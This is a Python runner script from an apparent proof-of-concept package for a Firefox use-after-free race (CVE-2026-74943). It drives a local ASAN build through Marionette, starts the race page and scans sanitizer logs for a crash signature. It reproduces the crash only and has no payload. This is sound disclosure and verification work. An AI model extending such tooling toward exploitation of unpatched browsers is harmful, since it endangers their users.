#!/usr/bin/env python3
"""
CVE-2026-74943 · optional Marionette-driven runner for the RasterImage
OnSurfaceDiscarded use-after-free race driver.

Connects to a Firefox started with --marionette, loads trigger.html, clicks the
race driver's start button, lets it run for a configurable number of seconds,
then scans a given ASAN log path for a heap-use-after-free signature and prints a
verdict.

This only produces a positive result against a LOCAL vulnerable ASAN build
(Firefox before 154 / ESR before 140.14, built with AddressSanitizer). It was
NOT executed in the environment that generated this file: no vulnerable ASAN
build is present there. It is provided for the author to run against a local
build. It triggers the defect and observes a sanitizer report; it makes no
attempt at controlled memory corruption or code execution.

Typical use:
  1. Start the vulnerable ASAN build with Marionette and an ASAN log path:
       ASAN_OPTIONS=abort_on_error=1:halt_on_error=0:log_path=/tmp/asan.log \\
         /path/to/asan/firefox --marionette --no-remote --profile ./poc-profile \\
         file:///abs/path/to/trigger.html
  2. Run this runner:
       python3 watch-asan.py --seconds 120 --asan-log /tmp/asan.log
"""

import argparse
import glob
import sys
import time

try:
    from marionette_driver.marionette import Marionette
except ImportError:
    sys.exit("Install the client first:  pip install marionette-driver")

HOST = "127.0.0.1"
PORT = 2828
UAF_SIGNATURE = "heap-use-after-free"


def scan_logs(asan_log):
    """Return the first matching log path that contains the UAF signature, or
    None. ASAN appends the pid to log_path, so match the glob."""
    for path in sorted(glob.glob(asan_log + "*")):
        try:
            with open(path, "r", errors="replace") as fh:
                if UAF_SIGNATURE in fh.read():
                    return path
        except OSError:
            continue
    return None


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--seconds", type=int, default=120,
                    help="how long to let the race driver run (default 120)")
    ap.add_argument("--asan-log", default="/tmp/asan.log",
                    help="ASAN log_path prefix passed to the build (default /tmp/asan.log)")
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--port", type=int, default=PORT)
    args = ap.parse_args()

    client = Marionette(host=args.host, port=args.port)
    print(f"[*] connecting to Marionette at {args.host}:{args.port}")
    client.start_session()
    build = client.session_capabilities.get("browserVersion", "unknown")
    print(f"[*] target build reports version {build}")

    client.set_context(client.CONTEXT_CONTENT)

    # The page may already be loaded via the command line. Click the start button
    # by id if it is present; otherwise the page is expected to auto-run.
    try:
        client.execute_script(
            "var b = document.getElementById('toggle');"
            "if (b && /start/i.test(b.textContent)) b.click();"
        )
        print("[*] race driver started")
    except Exception as exc:  # noqa: BLE001
        print(f"[!] could not click the start button ({exc}); assuming auto-run")

    print(f"[*] running for {args.seconds}s; watching {args.asan_log}*")
    deadline = time.time() + args.seconds
    hit = None
    while time.time() < deadline:
        hit = scan_logs(args.asan_log)
        if hit:
            break
        time.sleep(2)

    try:
        client.delete_session()
    except Exception:  # noqa: BLE001
        pass

    if hit:
        print(f"\n[+] heap-use-after-free recorded in {hit}")
        print("    Expected on a vulnerable ASAN build. Capture it for the writeup.")
        sys.exit(0)
    print("\n[*] no heap-use-after-free observed in the window.")
    print("    Expected on a patched or non-ASAN build. On a vulnerable ASAN")
    print("    build the race is probabilistic; increase --seconds and retry.")
    sys.exit(1)


if __name__ == "__main__":
    main()
